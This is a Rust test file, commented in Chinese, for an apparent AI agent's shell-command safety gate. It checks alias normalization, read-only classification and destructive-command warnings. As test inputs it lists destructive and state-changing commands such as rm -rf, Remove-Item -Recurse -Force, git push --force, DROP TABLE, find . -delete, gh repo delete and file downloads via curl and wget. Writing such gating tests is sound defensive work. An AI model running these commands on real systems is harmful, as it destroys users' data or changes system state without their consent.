        // 删除类别名 → remove-item（口径统一，缝隙闭合）
        for alias in ["rm", "del", "erase", "ri", "rd", "rmdir"] {
            assert_eq!(normalize_ps_alias(alias), "remove-item");
        }
        assert_eq!(normalize_ps_alias("mkdir"), "new-item");
        assert_eq!(normalize_ps_alias("md"), "new-item");
        assert_eq!(normalize_ps_alias("sleep"), "start-sleep");
        assert_eq!(normalize_ps_alias("ls"), "get-childitem");
        assert_eq!(normalize_ps_alias("dir"), "get-childitem");
        assert_eq!(normalize_ps_alias("gci"), "get-childitem");
        assert_eq!(normalize_ps_alias("cd"), "set-location");
        assert_eq!(normalize_ps_alias("cls"), "clear-host");
        assert_eq!(normalize_ps_alias("where"), "where-object");
        // 非别名原样返回（extract_command_name 产出的就是小写）
        assert_eq!(normalize_ps_alias("git"), "git");
        assert_eq!(normalize_ps_alias("remove-item"), "remove-item");
        // 脚本块一票否决落地后，②曾砍掉的 4 条已收回（脚本块形态由否决兜底）
        assert_eq!(normalize_ps_alias("foreach"), "foreach-object");
        assert_eq!(normalize_ps_alias("%"), "foreach-object");
        assert_eq!(normalize_ps_alias("?"), "where-object");
        assert_eq!(normalize_ps_alias("select"), "select-object");
    }

    #[test]
    pub fn test_alias_readonly_behavior() {
        // sleep → start-sleep（免问名单里有）→ 免问（方案 §2.2 体验改进）
        assert!(is_readonly_command_windows("sleep 5"));
        // ls / cat 在 pwsh 中是 Get-ChildItem / Get-Content 别名 → 免问
        assert!(is_readonly_command_windows("ls"));
        assert!(is_readonly_command_windows("cat README.md"));
        // 删除类别名归一后不在免问名单 → 弹卡（与 Remove-Item 同待遇，缝隙闭合）
        assert!(!is_readonly_command_windows("erase x"));
        assert!(!is_readonly_command_windows("ri x"));
        assert!(!is_readonly_command_windows("rm x"));
        // 无回归：cls/cd/echo/dir/type 归一后仍免问
        assert!(is_readonly_command_windows("cls"));
        assert!(is_readonly_command_windows("cd .."));
        assert!(is_readonly_command_windows("echo hello"));
        assert!(is_readonly_command_windows("dir"));
        assert!(is_readonly_command_windows("type file.txt"));
        // 管道：归一不改变各段的独立判定
        assert!(is_readonly_command_windows("dir | format-table"));
        // 脚本块一票否决：foreach/%/where/select 的脚本块形态全部弹卡
        assert!(!is_readonly_command_windows(
            "dir | foreach { Remove-Item x }"
        ));
        assert!(!is_readonly_command_windows("dir | % { Remove-Item x }"));
        assert!(!is_readonly_command_windows(
            "dir | where { Remove-Item x }"
        ));
        assert!(!is_readonly_command_windows(
            "dir | select { Remove-Item $_ }"
        ));
        // 无脚本块时：foreach 归一为 foreach-object（不在免问名单）→ 弹卡
        assert!(!is_readonly_command_windows("foreach -MemberName Name"));
        // 白名单收紧回归：可写盘/改状态的命令不能判为只读
        assert!(!is_readonly_command_windows(
            "Get-Content a.txt | Tee-Object -FilePath C:\\outside\\b.txt"
        ));
        assert!(!is_readonly_command_windows(
            "route add 1.2.3.4 mask 255.255.255.255 10.0.0.1"
        ));
        assert!(!is_readonly_command_windows(
            "arp -s 1.2.3.4 aa-bb-cc-dd-ee-ff"
        ));
        assert!(!is_readonly_command_windows("gh pr reopen 123"));
        assert!(!is_readonly_command_windows("gh repo delete foo/bar"));
        // Windows 的 dir（列出目录）命令仍为只读
        assert!(is_readonly_command_windows("dir D:\\external\\docs"));
    }

    // --- 破坏性命令警告 ---

    #[test]
    pub fn test_destructive_remove() {
        assert!(get_destructive_warning("Remove-Item -Recurse -Force C:\\temp").is_some());
        assert!(get_destructive_warning("rm -rf /tmp/test").is_some());
        // ① 补缺：-Force 单独命中；别名（del/ri）与 rm -r（非 -rf）命中
        assert!(get_destructive_warning("Remove-Item -Force secret.txt").is_some());
        assert!(get_destructive_warning("del -Recurse build").is_some());
        assert!(get_destructive_warning("ri x -Force").is_some());
        assert!(get_destructive_warning("rm -r old_dir").is_some());
        // 防误报：单文件删除是正常操作；词边界挡住内含 "-r"/"rm" 的 token
        assert!(get_destructive_warning("Remove-Item x.txt").is_none());
        assert!(get_destructive_warning("rm foo.txt").is_none());
        assert!(get_destructive_warning("rm --preserve-root x").is_none());
        assert!(get_destructive_warning("confirm -r x").is_none());
    }

    #[test]
    pub fn test_destructive_git() {
        assert!(get_destructive_warning("git reset --hard HEAD~1").is_some());
        assert!(get_destructive_warning("git push --force origin main").is_some());
        assert!(get_destructive_warning("git clean -fd").is_some());
        // ① 补缺：push 短标志 -f、clean --force、stash clear
        assert!(get_destructive_warning("git push -f origin main").is_some());
        assert!(get_destructive_warning("git clean --force").is_some());
        assert!(get_destructive_warning("git stash clear").is_some());
        // 防误报：--force-with-lease 带 lease 保护刻意不警示；-n 是 dry-run；词边界挡子串
        assert!(get_destructive_warning("git push --force-with-lease origin main").is_none());
        assert!(get_destructive_warning("git clean -n").is_none());
        assert!(get_destructive_warning("legit push --force").is_none());
    }

    #[test]
    pub fn test_destructive_sql() {
        assert!(get_destructive_warning("DROP TABLE users").is_some());
        assert!(get_destructive_warning("TRUNCATE TABLE logs").is_some());
    }

    #[test]
    pub fn test_destructive_system() {
        assert!(get_destructive_warning("Stop-Computer").is_some()); // 停止计算机
        assert!(get_destructive_warning("Clear-RecycleBin -Force").is_some()); // 清空回收站
    }

    #[test]
    pub fn test_not_destructive() {
        assert!(get_destructive_warning("Get-ChildItem").is_none());
        assert!(get_destructive_warning("git status").is_none());
        assert!(get_destructive_warning("echo hello").is_none());
    }
}

#[cfg(test)]
mod posix_readonly_tests {
    use super::is_readonly_command_for;
    use crate::infra::shell_dialect::ShellDialect;
    use std::path::PathBuf;

    fn bash() -> ShellDialect {
        ShellDialect::Bash {
            program: PathBuf::from("bash"),
            git_bash: true,
        }
    }

    /// 只读名单里"名字只读、参数可写"的命令必须按参数否决。
    /// 这些用例守的是 Git Bash 模式新增的暴露面：`sed -i` / `tee file` /
    /// `find -delete` / `curl -o` 都不能因为命令名在白名单里就免弹窗。
    #[test]
    fn write_capable_arguments_are_not_readonly() {
        let dialect = bash();
        for cmd in [
            "sed -i 's/a/b/' file.txt",
            "sed -i.bak 's/a/b/' file.txt",
            "sed -n '1w /tmp/out.txt' file.txt",
            "sed -f evil.sed file.txt",
            "awk -f evil.awk file.txt",
            "zip out.zip file.txt",
            "unzip a.zip -d /tmp/out",
            "unzip a.zip",
            "curl -D /tmp/headers.txt https://example.com",
            "curl -c /tmp/cookies.txt https://example.com",
            "curl --trace=/tmp/trace.txt https://example.com",
            "echo hi | tee log.txt",
            "find . -delete",
            "find . -exec rm {} +",
            "xargs rm",
            "wget https://example.com/a.zip",
            "curl -o out.bin https://example.com/a",
            "curl -O https://example.com/a",
            "sort -o out.txt in.txt",
            "uniq in.txt out.txt",
            "env FOO=1 rm x",
            "tar -czf a.tar.gz dir",
            "gzip file.txt",
        ] {
            assert!(
                !is_readonly_command_for(&dialect, cmd),
                "应判为非只读：{}",
                cmd
            );
        }
    }

    /// 纯读取形态仍要放行，避免收紧过头把正常命令全部弹卡。
    #[test]
    fn pure_read_forms_remain_readonly() {
        let dialect = bash();
        for cmd in [
            "sed -n '1,5p' file.txt",
            "cat file.txt",
            "find . -name '*.rs'",
            "curl -s https://example.com",
            "tar -tzf a.tar.gz",
            "gzip -l a.gz",
            "sort file.txt",
            "uniq file.txt",
            r#"rg "a => b" src/"#,
            r#"grep "->" README.md"#,
            r#"git log --format="%h -> %s" -n 5"#,
        ] {
            assert!(
                is_readonly_command_for(&dialect, cmd),
                "应判为只读：{}",
                cmd
            );
        }
    }

    /// 多重重定向漏检回归：首个重定向指向空设备但后续重定向落盘，必须判为非只读
    #[test]
    fn redirect_after_null_device_is_not_readonly() {
        let bash_dialect = bash();
        assert!(!is_readonly_command_for(
            &bash_dialect,
            "git status 2>/dev/null > out.txt"
        ));
        assert!(!is_readonly_command_for(&bash_dialect, r#"ls >"out.txt""#));
        assert!(!super::is_readonly_command_windows(
            "Get-ChildItem > $null; Write-Output hi > out.txt"
        ));
        assert!(super::is_readonly_command_windows(
            r#"Select-String "a => b" a.txt"#
        ));
    }
}
